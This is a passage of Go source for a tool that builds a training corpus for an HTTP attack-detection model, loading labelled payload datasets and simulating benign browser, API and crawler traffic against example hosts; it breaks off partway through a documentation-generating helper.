//go:build minirehs_regions

// Command secvec-cluster-train builds an authentic 104d stateful secondary
// analysis corpus from local datasets and realistic multi-packet HTTP and
// payload scenarios. It never ships a model; fit.py trains the SVHCLU01 file.
package main

import (
	"bufio"
	"bytes"
	"encoding/binary"
	"encoding/json"
	"flag"
	"fmt"
	"math"
	"math/bits"
	"net/netip"
	"net/url"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/yaklang/secvec"
)

const (
	stateRowBytes   = 432
	milestoneFinal  = 0
	baseTimestampNs = int64(1_700_000_000_000) * int64(1_000_000)
)

type datasetRow struct {
	ID              string  `json:"id"`
	Label           string  `json:"label"`
	Payload         string  `json:"payload"`
	IsHardNegative  bool    `json:"is_hard_negative"`
	Genre           string  `json:"genre"`
	Source          string  `json:"source"`
	Product         string  `json:"product"`
	RawRequest      string  `json:"raw_request"`
	RawResponse     string  `json:"raw_response"`
	LatencyMs       float64 `json:"latency_ms"`
	ExpectedTraffic string  `json:"expected_traffic"`
}

type textSample struct {
	Payload string
	Label   string
	Genre   string
}

type corpus struct {
	benignNormal []textSample
	oodBenign    []textSample
	hardTech     []textSample
	attackKinds  map[string][]string
	attackMisc   []string
	crawlerUA    []string
	reconUA      []string
	flows        []datasetRow
}

func readJSONL(path string, visit func(datasetRow)) error {
	f, err := os.Open(path)
	if err != nil {
		return err
	}
	defer f.Close()
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 64*1024), 8*1024*1024)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" {
			continue
		}
		var row datasetRow
		if err := json.Unmarshal([]byte(line), &row); err != nil {
			return fmt.Errorf("parse %s: %w", path, err)
		}
		visit(row)
	}
	return sc.Err()
}

func appendCapped(dst *[]textSample, sample textSample, capN int) {
	if len(*dst) >= capN || sample.Payload == "" {
		return
	}
	*dst = append(*dst, sample)
}

func attackKind(label string) string {
	switch label {
	case "AtkSQLi":
		return "sqli"
	case "AtkXSS":
		return "xss"
	case "AtkCMDi", "AtkCodeWebShell", "AtkJNDI":
		return "cmdi"
	case "AtkPathTraversal":
		return "path"
	case "AtkSSTI":
		return "ssti"
	case "AtkNoSQLiLDAPi", "AtkAuthTamper", "AtkPromptInjection", "AtkDeserialization",
		"AtkXXE", "AtkSSRF", "AtkOpenRedirect", "AtkCRLF":
		return "misc"
	default:
		return ""
	}
}

func loadCorpus(dir string) (*corpus, error) {
	c := &corpus{attackKinds: make(map[string][]string)}
	addAttack := func(label, payload string) {
		if payload == "" || len(payload) > 600 {
			return
		}
		kind := attackKind(label)
		if kind == "" {
			return
		}
		if len(c.attackKinds[kind]) < 1600 {
			c.attackKinds[kind] = append(c.attackKinds[kind], payload)
		}
		if len(c.attackMisc) < 2500 {
			c.attackMisc = append(c.attackMisc, payload)
		}
	}
	addSample := func(row datasetRow, allowHardLength int) {
		if row.Payload == "" {
			return
		}
		sample := textSample{Payload: row.Payload, Label: row.Label, Genre: row.Genre}
		if strings.HasPrefix(row.Label, "Atk") {
			addAttack(row.Label, row.Payload)
			return
		}
		if !strings.HasPrefix(row.Label, "Benign") {
			return
		}
		if row.IsHardNegative {
			if len(row.Payload) >= 16 && len(row.Payload) <= allowHardLength {
				appendCapped(&c.hardTech, sample, 3000)
			}
			return
		}
		if len(row.Payload) <= 512 {
			appendCapped(&c.benignNormal, sample, 1800)
		}
	}

	if err := readJSONL(filepath.Join(dir, "wild_github_benchmark.jsonl"), func(row datasetRow) {
		addSample(row, 2048)
	}); err != nil {
		return nil, err
	}
	if err := readJSONL(filepath.Join(dir, "payloads_hackskills_patt.jsonl"), func(row datasetRow) {
		addSample(row, 1024)
	}); err != nil {
		return nil, err
	}
	if err := readJSONL(filepath.Join(dir, "external_ood_train.jsonl"), func(row datasetRow) {
		if strings.HasPrefix(row.Label, "Benign") && !row.IsHardNegative {
			if row.Payload != "" && len(row.Payload) <= 512 && len(c.oodBenign) < 1800 {
				c.oodBenign = append(c.oodBenign, textSample{Payload: row.Payload, Label: row.Label, Genre: row.Genre})
			}
			return
		}
		addSample(row, 2048)
	}); err != nil {
		return nil, err
	}
	for _, name := range []string{"crawler_identity_train.jsonl", "crawler_identity_holdout.jsonl"} {
		if err := readJSONL(filepath.Join(dir, name), func(row datasetRow) {
			switch row.Label {
			case "BenignCrawlerBot":
				if row.Payload != "" {
					c.crawlerUA = append(c.crawlerUA, row.Payload)
				}
			case "ReconScannerProbe":
				if row.Payload != "" {
					c.reconUA = append(c.reconUA, row.Payload)
				}
			}
		}); err != nil {
			return nil, err
		}
	}
	if err := readJSONL(filepath.Join(dir, "http_flows.jsonl"), func(row datasetRow) {
		if row.RawRequest != "" {
			c.flows = append(c.flows, row)
		}
	}); err != nil {
		return nil, err
	}
	if len(c.crawlerUA) == 0 {
		c.crawlerUA = []string{
			"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
			"Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
		}
	}
	if len(c.reconUA) == 0 {
		c.reconUA = []string{"Mozilla/5.0 (compatible; ReconScanner/1.0; +https://scanner.example/)"}
	}
	return c, nil
}

// ==================== Raw request builders ====================

func browserUA(user int) string {
	switch user % 5 {
	case 0:
		return "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
	case 1:
		return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.0.0"
	case 2:
		return "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0"
	case 3:
		return "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15"
	default:
		return "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"
	}
}

func toolUA(i int) string {
	switch i % 5 {
	case 0:
		return "python-requests/2.31.0"
	case 1:
		return "python-httpx/0.27.0"
	case 2:
		return "curl/8.4.0"
	case 3:
		return "Go-http-client/1.1"
	default:
		return "python-httpx/0.27.0 claude-agent"
	}
}

func cookieFor(prefix string, group uint64, user int) string {
	return fmt.Sprintf("Cookie: connect.sid=s%%3A%s-%d-u%d%%3D%%3D; _ga=GA1.2.%d.%d\r\n",
		prefix, group, user, 1000+int(group%100000), 200+user)
}

func compactCookieFor(prefix string, group uint64, user int, withGA bool) string {
	cookie := fmt.Sprintf("Cookie: connect.sid=s%%3A%s-%d-u%d%%3D%%3D", prefix, group, user)
	if withGA {
		cookie += fmt.Sprintf("; _ga=GA1.2.%d.%d", 1000+int(group%100000), 200+user)
	}
	return cookie + "\r\n"
}

func browserHeaders(group uint64, user int) string {
	var b strings.Builder
	b.WriteString("User-Agent: " + browserUA(user) + "\r\n")
	b.WriteString("Accept-Language: en-US,en;q=0.9\r\n")
	b.WriteString("Accept: text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8\r\n")
	b.WriteString("Sec-Fetch-Mode: navigate\r\n")
	b.WriteString("Sec-Fetch-Site: same-origin\r\n")
	b.WriteString("Sec-Fetch-Dest: document\r\n")
	b.WriteString("Sec-Fetch-User: ?1\r\n")
	extra := []string{
		"Sec-CH-UA-Mobile: ?0\r\n",
		"Sec-CH-UA-Platform: \"macOS\"\r\n",
		"Sec-CH-UA: \"Chromium\";v=\"124\"\r\n",
		"Upgrade-Insecure-Requests: 1\r\n",
		"Cache-Control: max-age=0\r\n",
	}
	for k := 0; k < 2; k++ {
		h := extra[(int(group)+user+k)%len(extra)]
		if !strings.Contains(b.String(), h[:len(strings.Split(h, ":")[0])]) {
			b.WriteString(h)
		}
	}
	b.WriteString(cookieFor("us", group, user))
	authToken := fmt.Sprintf("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2Vy%04dIn0.sig%016x",
		user, uint64(group+1)*0x9e3779b97f4a7c15+uint64(user))
	b.WriteString("Authorization: Bearer " + authToken + "\r\n")
	return b.String()
}

// browserHeadersTier models three realistic browser header tiers:
// 0 = full navigation stack + cookie + bearer JWT,
// 1 = partial optional headers + cookie + bearer JWT,
// 2 = compact cookie-only browser XHR (no Sec-Fetch-*, no bearer).
func browserHeadersTier(group uint64, user, tier int) string {
	switch ((tier % 3) + 3) % 3 {
	case 1:
		var b strings.Builder
		b.WriteString("User-Agent: " + browserUA(user) + "\r\n")
		b.WriteString("Accept-Language: en-US,en;q=0.9\r\n")
		b.WriteString("Accept: application/json\r\n")
		b.WriteString("Sec-Fetch-Mode: navigate\r\n")
		extra := []string{
			"Upgrade-Insecure-Requests: 1\r\n",
			"Referer: https://portal.example.com/search?q=%E4%BC%81%E4%B8%9A%E6%8A%A5%E8%A1%A8\r\n",
			"Cache-Control: max-age=0\r\n",
			"DNT: 1\r\n",
		}
		n := 1 + (int(group)+user)%2
		for k := 0; k < n; k++ {
			b.WriteString(extra[(int(group)+user+k)%len(extra)])
		}
		b.WriteString(cookieFor("us", group, user))
		authToken := fmt.Sprintf("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2Vy%04dIn0.sig%016x",
			user, uint64(group+1)*0x9e3779b97f4a7c15+uint64(user))
		b.WriteString("Authorization: Bearer " + authToken + "\r\n")
		return b.String()
	case 2:
		withGA := (int(group)+user)%2 == 0
		cookie := compactCookieFor("us", group, user, withGA)
		return cookie + "User-Agent: " + browserUA(user) + "\r\n"
	default:
		return browserHeaders(group, user)
	}
}

func rawGET(host, path, headers string) []byte {
	return []byte("GET " + path + " HTTP/1.1\r\nHost: " + host + "\r\n" + headers + "\r\n")
}

func rawPOST(host, path, headers string, body []byte) []byte {
	var b strings.Builder
	b.Grow(len(path) + len(headers) + len(body) + 128)
	b.WriteString("POST ")
	b.WriteString(path)
	b.WriteString(" HTTP/1.1\r\nHost: ")
	b.WriteString(host)
	b.WriteString("\r\n")
	b.WriteString(headers)
	b.WriteString("Content-Length: ")
	b.WriteString(strconv.Itoa(len(body)))
	b.WriteString("\r\n\r\n")
	b.Write(body)
	return []byte(b.String())
}

func jsonBytes(fields map[string]any) []byte {
	b, _ := json.Marshal(fields)
	return b
}

func statusFromResponse(resp string) int {
	line := resp
	if i := strings.IndexByte(line, '\n'); i >= 0 {
		line = line[:i]
	}
	fields := strings.Fields(strings.TrimSpace(line))
	if len(fields) >= 2 {
		if code, err := strconv.Atoi(fields[1]); err == nil {
			return code
		}
	}
	return 200
}

func ip4(a, b, c, d int) netip.Addr {
	return netip.AddrFrom4([4]byte{byte(a), byte(b), byte(c), byte(d)})
}

func pickSample(pool []textSample, i int) string {
	if len(pool) == 0 {
		return "quarterly operations review notes and documentation update"
	}
	return pool[i%len(pool)].Payload
}

func pickString(pool []string, i int) string {
	if len(pool) == 0 {
		return "neutral probe value"
	}
	return pool[i%len(pool)]
}

// ==================== Scenario runner and emission ====================

type generator struct {
	c      *corpus
	d      *secvec.HTTPDetector
	cfg    secvec.HTTPMultiConfig
	w      *secvec.HTTPRegionWorkspace
	pmodel *secvec.Model
	sc     *secvec.StateClusterer
	rows   bytes.Buffer

	normalPool []textSample

	seen       map[[secvec.DimStateModelActive]float32]uint8
	groupID    uint64
	nextRecord uint64
	totalRows  int

	quadrantRows      map[string]int
	cmsWork           map[string][]string
	splitRows         map[int]int
	familyRows        map[int]int
	splitFamilyRows   map[int]map[int]int
	quadrantScenarios map[string]int
}

type emitKey struct {
	view  secvec.ClusterViewKind
	key   uint64
	count uint32
	fam   uint8
}

type scenarioRun struct {
	g          *generator
	groupID    uint64
	split      uint8
	quadrant   string
	category   string
	salt       [32]byte
	nowNs      int64
	allowed    uint8
	onlyAttack bool
	attack     [3]map[uint64]uint8
	emitted    map[emitKey]bool
	snapshot   []secvec.StateClusterSummary
}

func scenarioSalt(id uint64) [32]byte {
	var salt [32]byte
	x := id*0x9e3779b97f4a7c15 + 0xd1b54a32d192ed03
	for i := range salt {
		x ^= x >> 12
		x ^= x << 25
		x ^= x >> 27
		salt[i] = byte(x >> 32)
	}
	return salt
}

func splitFor(index int) uint8 {
	// Each block of ten scenarios is an exact 6/2/2 split; rotating the
	// block pattern keeps split independent of i%5 packet-count variants.
	p := index % 10
	block := index / 10
	r := (p + 3*(block%10)) % 10
	switch {
	case r < 6:
		return 0
	case r < 8:
		return 1
	default:
		return 2
	}
}

func (g *generator) startScenario(quadrant, category string, index int, allowed uint8, onlyAttack bool) *scenarioRun {
	g.groupID++
	g.sc.Reset()
	split := splitFor(index)
	g.quadrantScenarios[quadrant]++
	run := &scenarioRun{
		g:          g,
		groupID:    g.groupID,
		split:      split,
		quadrant:   quadrant,
		category:   category,
		salt:       scenarioSalt(g.groupID),
		nowNs:      baseTimestampNs + int64(g.groupID%10000)*int64(1_000_000),
		allowed:    allowed,
		onlyAttack: onlyAttack,
		emitted:    make(map[emitKey]bool),
	}
	for i := range run.attack {
		run.attack[i] = make(map[uint64]uint8)
	}
	return run
}

func (r *scenarioRun) markAttack(view secvec.ClusterViewKind, key uint64, fam uint8) {
	if key != 0 && int(view) >= 0 && int(view) < len(r.attack) {
		r.attack[view][key] = fam
	}
}

func (r *scenarioRun) hasAttack() bool {
	for v := range r.attack {
		if len(r.attack[v]) > 0 {
			return true
		}
	}
	return false
}

func (r *scenarioRun) consume(obs secvec.StateObservation, attackFam uint8) {
	assess := r.g.sc.ObserveLive(obs)
	if attackFam != 0 {
		refs := assess.Refs
		r.markAttack(secvec.ClusterViewActor, refs.ActorKey, attackFam)
		r.markAttack(secvec.ClusterViewRouteShape, refs.RouteKey, attackFam)
		r.markAttack(secvec.ClusterViewCampaign, refs.CampaignKey, attackFam)
	}
	r.g.maybeEmit(r, false)
}

func (r *scenarioRun) httpObserve(raw []byte, meta secvec.ObserveMeta, attackFam uint8) {
	meta.RecordID = r.g.nextRecord
	r.g.nextRecord++
	meta.TimestampNs = r.nowNs
	meta.TenantSalt = r.salt
	if !meta.ClientAddr.IsValid() {
		meta.ClientAddr = ip4(198, 51, 100, 10)
	}
	_, obs, err := r.g.d.ObserveResultInto(raw, r.g.cfg, nil, r.g.w, secvec.HTTPInputComplete, meta)
	if err != nil {
		panic(err)
	}
	r.consume(obs, attackFam)
}

func (r *scenarioRun) payloadObserve(raw []byte, meta secvec.ObserveMeta, attackFam uint8) {
	meta.RecordID = r.g.nextRecord
	r.g.nextRecord++
	meta.TimestampNs = r.nowNs
	meta.TenantSalt = r.salt
	if !meta.ClientAddr.IsValid() {
		meta.ClientAddr = ip4(198, 51, 100, 11)
	}
	_, obs, err := r.g.pmodel.ObservePayloadResult(raw, secvec.PayloadResultOptions{}, meta)
	if err != nil {
		panic(err)
	}
	r.consume(obs, attackFam)
}

func (r *scenarioRun) finish() {
	r.g.maybeEmit(r, true)
}

func milestoneCount(count uint32) bool {
	return count >= 2 && bits.Len32(count)-bits.TrailingZeros32(count) <= 2
}

func (g *generator) maybeEmit(r *scenarioRun, final bool) {
	if r.onlyAttack && !r.hasAttack() {
		return
	}
	r.snapshot = g.sc.SnapshotInto(r.snapshot[:0], 2)
	for i := range r.snapshot {
		s := &r.snapshot[i]
		view := s.View
		if view > secvec.ClusterViewCampaign {
			continue
		}
		if r.allowed&(1<<uint8(view)) == 0 {
			continue
		}
		fam := r.attack[view][s.Key]
		if r.onlyAttack && fam == 0 {
			continue
		}
		if !final && !milestoneCount(s.Count) {
			continue
		}
		ek := emitKey{view: view, key: s.Key, count: s.Count, fam: fam}
		if r.emitted[ek] {
			continue
		}
		r.emitted[ek] = true
		g.emitRow(r, s, fam)
	}
}

func (g *generator) emitRow(r *scenarioRun, s *secvec.StateClusterSummary, attackFam uint8) {
	vec := secvec.BuildStateModelVector(&s.Features, s.View)
	var key [secvec.DimStateModelActive]float32
	copy(key[:], vec[:secvec.DimStateModelActive])
	if prev, ok := g.seen[key]; ok && prev != r.split {
		return
	}
	if _, ok := g.seen[key]; !ok {
		g.seen[key] = r.split
	}
	var row [stateRowBytes]byte
	label := uint8(0)
	family := uint8(0)
	if attackFam != 0 {
		label = 1
		family = attackFam
	}
	flags := uint8(0)
	if s.MayResolveBenign {
		flags |= 1
	}
	flags |= uint8(s.View&3) << 1
	row[0] = r.split
	row[1] = label
	row[2] = family
	row[3] = flags
	binary.LittleEndian.PutUint32(row[4:8], s.Count)
	binary.LittleEndian.PutUint64(row[8:16], r.groupID)
	for i := 0; i < secvec.DimStateModelVec; i++ {
		binary.LittleEndian.PutUint32(row[16+4*i:], math.Float32bits(vec[i]))
	}
	g.rows.Write(row[:])
	g.totalRows++
	g.quadrantRows[r.quadrant]++
	g.splitRows[int(r.split)]++
	g.familyRows[int(family)]++
	if g.splitFamilyRows[int(r.split)] == nil {
		g.splitFamilyRows[int(r.split)] = make(map[int]int)
	}
	g.splitFamilyRows[int(r.split)][int(family)]++
}

// ==================== Scenario cohorts ====================

func (g *generator) buildN1() {
	normalPool := g.normalPool
	routes := []string{"/portal/articles", "/api/v1/catalog/search", "/shop/featured", "/docs/handbook", "/api/v1/orders", "/search"}

	// N1-1 multi-user browsing.
	for i := 0; i < 100; i++ {
		r := g.startScenario("N1", "N1_multi_user", i, 1<<uint8(secvec.ClusterViewActor)|1<<uint8(secvec.ClusterViewRouteShape), false)
		highVolume := i%5 == 0
		steady := i%7 == 2 || i%11 == 4
		steadyMs := 100
		if i%2 == 1 {
			steadyMs = 220
		}
		users := 3 + i%4
		perUser := 2 + (i/7)%3
		if highVolume {
			users = 6 + i%7
			perUser = 10 + (i/3)%7
		}
		tier := i % 3
		route := routes[i%len(routes)]
		host := "portal.example.com"
		if i%3 == 0 {
			host = "shop.example.com"
		}
		for p := 0; p < perUser; p++ {
			for u := 0; u < users; u++ {
				delay := 90 + (i*53+u*97+p*31)%310
				if steady {
					delay = steadyMs
				}
				r.nowNs += int64(delay) * int64(1_000_000)
				payload := pickSample(normalPool, i*131+u*17+p*7)
				var raw []byte
				path := route
				if route == "/api/v1/catalog/search" || route == "/search" {
					path = route + "?q=" + url.QueryEscape(payload)
				}
				headers := browserHeadersTier(r.groupID, u, tier)
				if (u+p)%4 == 3 {
					body := jsonBytes(map[string]any{"title": fmt.Sprintf("Draft review %d", i+u), "content": payload})
					headers += "Content-Type: application/json\r\n"
					raw = rawPOST(host, route, headers, body)
				} else {
					raw = rawGET(host, path, headers)
				}
				meta := secvec.ObserveMeta{ClientAddr: ip4(203, 0, 113, 20+u), StatusCode: 200, LatencyMs: float64(18 + (i+u)%12)}
				r.httpObserve(raw, meta, 0)
			}
		}
		r.finish()
	}

	// N1-2 single-user browsing.
	for i := 0; i < 30; i++ {
		r := g.startScenario("N1", "N1_single_user", i, 3, false)
		route := routes[i%len(routes)]
		packets := 4 + i%9
		if i%5 == 0 {
			packets = 45 + (i*7)%36
		}
		steady := i%6 == 0 || i%9 == 5
		steadyMs := 100
		if i%2 == 1 {
			steadyMs = 220
		}
		tier := i % 3
		for k := 0; k < packets; k++ {
			delay := 120 + (i*37+k*83)%420
			if steady {
				delay = steadyMs
			}
			r.nowNs += int64(delay) * int64(1_000_000)
			payload := pickSample(normalPool, i*79+k*11)
			path := route
			if route == "/api/v1/catalog/search" || route == "/search" {
				path = route + "?q=" + url.QueryEscape(payload)
			}
			raw := rawGET("portal.example.com", path, browserHeadersTier(r.groupID, 0, tier))
			meta := secvec.ObserveMeta{ClientAddr: ip4(203, 0, 113, 40+i%10), StatusCode: 200, LatencyMs: float64(20 + k%8)}
			r.httpObserve(raw, meta, 0)
		}
		r.finish()
	}

	// N1-3 JSON APIs and form posts.
	for i := 0; i < 25; i++ {
		r := g.startScenario("N1", "N1_api_form", i, 3, false)
		users := 2 + i%4
		route := "/api/v1/documents/preview"
		if i%3 == 0 {
			route = "/api/v1/forms/submit"
		}
		for p := 0; p < 2+i%3; p++ {
			for u := 0; u < users; u++ {
				r.nowNs += int64(150+(i*41+u*67+p*23)%360) * int64(1_000_000)
				payload := pickSample(normalPool, i*97+u*13+p*5)
				headers := browserHeadersTier(r.groupID, u, i%3)
				var raw []byte
				if i%3 == 0 {
					headers += "Content-Type: application/x-www-form-urlencoded\r\n"
					body := []byte("title=" + url.QueryEscape(fmt.Sprintf("Update %d", i+u)) + "&body=" + url.QueryEscape(payload))
					raw = rawPOST("api.example.com", route, headers, body)
				} else {
					headers += "Content-Type: application/json\r\n"
					body := jsonBytes(map[string]any{"article_id": 20000 + i*10 + u, "title": fmt.Sprintf("Review %d", p), "content": payload})
					raw = rawPOST("api.example.com", route, headers, body)
				}
				meta := secvec.ObserveMeta{ClientAddr: ip4(198, 51, 100, 30+u), StatusCode: 200, LatencyMs: float64(21 + (i+u)%9)}
				r.httpObserve(raw, meta, 0)
			}
		}
		r.finish()
	}

	// N1-4 benign crawler bots with real UAs from datasets.
	for i := 0; i < 25; i++ {
		r := g.startScenario("N1", "N1_crawler", i, 3, false)
		crawlers := 1 + i%3
		paths := []string{"/robots.txt", "/products/123", "/articles/handbook", "/sitemap.xml"}
		route := paths[i%len(paths)]
		rounds := 3 + i%5
		for k := 0; k < rounds; k++ {
			for u := 0; u < crawlers; u++ {
				r.nowNs += int64(180+(i*29+u*41+k*73)%500) * int64(1_000_000)
				ua := pickString(g.c.crawlerUA, i*7+u)
				headers := "User-Agent: " + ua + "\r\nAccept: */*\r\nAccept-Language: en-US,en;q=0.5\r\n\r\n"
				raw := rawGET("shop.example.com", route, headers)
				meta := secvec.ObserveMeta{ClientAddr: ip4(198, 51, 100, 110+u), StatusCode: 200, LatencyMs: float64(12 + k%7)}
				r.httpObserve(raw, meta, 0)
			}
		}
		r.finish()
	}

	// N1-5 payload model benign traffic via ObservePayloadResult.
	for i := 0; i < 25; i++ {
		r := g.startScenario("N1", "N1_payload_model", i, 3, false)
		users := 3 + i%4
		for p := 0; p < 2+i%3; p++ {
			for u := 0; u < users; u++ {
				r.nowNs += int64(140+(i*31+u*59+p*17)%320) * int64(1_000_000)
				payload := pickSample(normalPool, i*101+u*19+p*3)
				meta := secvec.ObserveMeta{
					ClientAddr: ip4(198, 51, 100, 150+u),
					StatusCode: 200,
					LatencyMs:  float64(16 + (i+u)%10),
					SessionKey: []byte(fmt.Sprintf("n1-session-%d-%d", r.groupID, u)),
					RouteKey:   "/api/v1/payload/analyze",
				}
				r.payloadObserve([]byte(payload), meta, 0)
			}
		}
		r.finish()
	}

	// N1-6 real HTTP flow requests where expected traffic is benign.
	benignFlows := 0
	screenCfg, err := secvec.DefaultHTTPScreenConfig()
	if err != nil {
		panic(err)
	}
	screenW := new(secvec.HTTPRegionWorkspace)
	defer screenW.Close()
	flowSalt := scenarioSalt(0x4e313646)
	for _, fl := range g.c.flows {
		if benignFlows >= 30 {
			break
		}
		if !strings.HasPrefix(fl.ExpectedTraffic, "TfcNormal") {
			continue
		}
		status := statusFromResponse(fl.RawResponse)
		if status == 0 {
			status = 200
		}
		lat := fl.LatencyMs
		if lat <= 0 {
			lat = 20
		}
		screenRes, _, err := g.d.ObserveResultInto([]byte(fl.RawRequest), screenCfg, nil, screenW, secvec.HTTPInputComplete, secvec.ObserveMeta{
			RecordID:    uint64(700000 + benignFlows),
			TimestampNs: baseTimestampNs + int64(benignFlows)*int64(200_000_000),
			TenantSalt:  flowSalt,
			ClientAddr:  ip4(198, 51, 100, 180+benignFlows%3),
			StatusCode:  status,
			LatencyMs:   lat,
		})
		if err != nil || screenRes.Alert {
			continue
		}
		benignFlows++
		r := g.startScenario("N1", "N1_http_flow", benignFlows-1, 3, false)
		for k := 0; k < 4; k++ {
			r.nowNs += int64(160+(benignFlows*43+k*37)%300) * int64(1_000_000)
			meta := secvec.ObserveMeta{
				ClientAddr: ip4(198, 51, 100, 180+k%3),
				StatusCode: status,
				LatencyMs:  lat,
			}
			r.httpObserve([]byte(fl.RawRequest), meta, 0)
		}
		r.finish()
	}
}

func (g *generator) preselectNormalPayloads() []textSample {
	screenCfg, err := secvec.DefaultHTTPScreenConfig()
	if err != nil {
		panic(err)
	}
	screenW := new(secvec.HTTPRegionWorkspace)
	defer screenW.Close()
	salt := scenarioSalt(0x4e6f726d616c)
	seen := make(map[string]bool)
	out := make([]textSample, 0, len(g.c.benignNormal)+len(g.c.oodBenign))
	idx := 0
	appendScreened := func(sample textSample) {
		if sample.Payload == "" || seen[sample.Payload] {
			return
		}
		idx++
		meta := secvec.ObserveMeta{
			RecordID:    uint64(800000 + idx),
			TimestampNs: baseTimestampNs + int64(idx)*int64(200_000_000),
			TenantSalt:  salt,
			ClientAddr:  ip4(198, 51, 100, 20+idx%20),
			StatusCode:  200,
			LatencyMs:   float64(18 + idx%11),
		}
		pRes, _, err := g.pmodel.ObservePayloadResult([]byte(sample.Payload), secvec.PayloadResultOptions{}, meta)
		if err != nil || pRes.Alert {
			return
		}
		getPath := "/api/v1/catalog/search?q=" + url.QueryEscape(sample.Payload) + "&page=1"
		getRaw := rawGET("portal.example.com", getPath, browserHeaders(0x88, idx%9))
		hRes, _, err := g.d.ObserveResultInto(getRaw, screenCfg, nil, screenW, secvec.HTTPInputComplete, meta)
		if err != nil || hRes.Alert || !hRes.Coverage.Complete || hRes.ProtocolAnomaly {
			return
		}
		postMeta := meta
		postMeta.RecordID++
		postMeta.TimestampNs += int64(200_000_000)
		headers := browserHeaders(0x88, idx%9) + "Content-Type: application/json\r\n"
		body := jsonBytes(map[string]any{
			"article_id": 20000 + idx,
			"title":      "Operations review",
			"content":    sample.Payload,
		})
		postRaw := rawPOST("portal.example.com", "/api/v1/documents/preview", headers, body)
		pHttpRes, _, err := g.d.ObserveResultInto(postRaw, screenCfg, nil, screenW, secvec.HTTPInputComplete, postMeta)
		if err != nil || pHttpRes.Alert || !pHttpRes.Coverage.Complete || pHttpRes.ProtocolAnomaly {
			return
		}
		seen[sample.Payload] = true
		out = append(out, sample)
	}
	for _, sample := range g.c.benignNormal {
		appendScreened(sample)
	}
	for _, sample := range g.c.oodBenign {
		appendScreened(sample)
	}
	return out
}

func (g *generator) preselectCMSPayloads() map[string][]string {
	cmsWork := make(map[string][]string)
	// Re-use a dedicated screening workspace so selection never contaminates rows.
	w, err := secvec.DefaultHTTPScreenConfig()
	if err != nil {
		panic(err)
	}
	screenW := new(secvec.HTTPRegionWorkspace)
	defer screenW.Close()
	salt := scenarioSalt(0x51a7c0de)
	seen := make(map[string]bool)
	attempts := 0
	for _, sample := range g.c.hardTech {
		if attempts > 900 {
			break
		}
		if len(cmsWork) >= 5 && len(cmsWork[sample.Label]) >= 40 {
			continue
		}
		if seen[sample.Payload] || len(sample.Payload) > 2048 {
			continue
		}
		attempts++
		body := jsonBytes(map[string]any{"article_id": 20000 + attempts, "title": "Operations " + sample.Label, "content": sample.Payload})
		headers := browserHeaders(0x99, attempts%9) + "Content-Type: application/json\r\n"
		raw := rawPOST("cms.example.com", "/cms/articles/save", headers, body)
		meta := secvec.ObserveMeta{
			RecordID:    uint64(900000 + attempts),
			TimestampNs: baseTimestampNs + int64(attempts)*int64(200_000_000),
			TenantSalt:  salt,
			ClientAddr:  ip4(198, 51, 100, 200+attempts%20),
			StatusCode:  200,
			LatencyMs:   float64(24 + attempts%9),
		}
		res, obs, err := g.d.ObserveResultInto(raw, w, nil, screenW, secvec.HTTPInputComplete, meta)
		if err != nil {
			continue
		}
		if res.Alert || !res.Coverage.Complete || res.ProtocolAnomaly ||
			obs.Envelope.Flags()&secvec.StateFlagMayResolveBenign == 0 {
			continue
		}
		seen[sample.Payload] = true
		label := sample.Label
		if label == "" {
			label = sample.Genre
		}
		if label == "" {
			label = "BenignDoc"
		}
		if len(cmsWork[label]) < 40 {
			cmsWork[label] = append(cmsWork[label], sample.Payload)
		}
	}
	return cmsWork
}

var cmsDocTopics = []string{
	"PostgreSQL indexing guide", "HTTP caching strategy", "Go worker pool tuning", "Docker image layering",
	"CSS grid responsive layout", "TLS session ticket rotation", "Structured log correlation", "Zero downtime migrations",
	"Kafka consumer lag monitoring", "Static asset fingerprinting", "Feature flag governance", "Latency percentile analysis",
	"GraphQL query cost control", "Load balancer health probes", "Disaster recovery rehearsals", "Redis eviction tuning",
	"Service mesh retries", "Canary deployment rollback", "OpenTelemetry tracing", "gRPC stream backpressure",
	"Database connection pooling", "Distributed lock renewal", "Consistent hashing shards", "Batch job checkpointing",
	"Read replica lag alerts", "Write ahead log retention", "Column store compression", "Full text search analyzers",
}

func cmsTechnicalDoc(idx int) string {
	topic := cmsDocTopics[idx%len(cmsDocTopics)]
	var sb strings.Builder
	fmt.Fprintf(&sb, "# %s Guide (%d)\n\n", topic, idx+1)
	fmt.Fprintf(&sb, "In this tutorial section %d.1 we review %s and explain how each component works in production applications with careful rollout checks.\n\n", idx+1, topic)
	switch idx % 4 {
	case 0:
		fmt.Fprintf(&sb, "```sql\nSELECT id, title FROM articles WHERE author_id = %d;\n```\n\n", 100+idx)
	case 1:
		fmt.Fprintf(&sb, "```html\n<div class=\"note\">For %s, use a covering index, measure the query plan, and update statistics after bulk imports.</div>\n```\n\n", topic)
	case 2:
		fmt.Fprintf(&sb, "```go\nfunc loadArticle%d(id int) error { return nil }\n```\n\n", idx)
	default:
		fmt.Fprintf(&sb, "```yaml\narticle_id: %d\nretries: 3\n```\n\n", 300+idx)
	}
	if idx%3 == 0 {
		fmt.Fprintf(&sb, "<div class=\"note\">For %s, use a covering index, measure the query plan, and update statistics after bulk imports.</div>\n\n", topic)
	} else if idx%3 == 1 {
		sb.WriteString("<div class=\"callout\">Review the deployment checklist and verify cached responses after each schema change.</div>\n\n")
	}
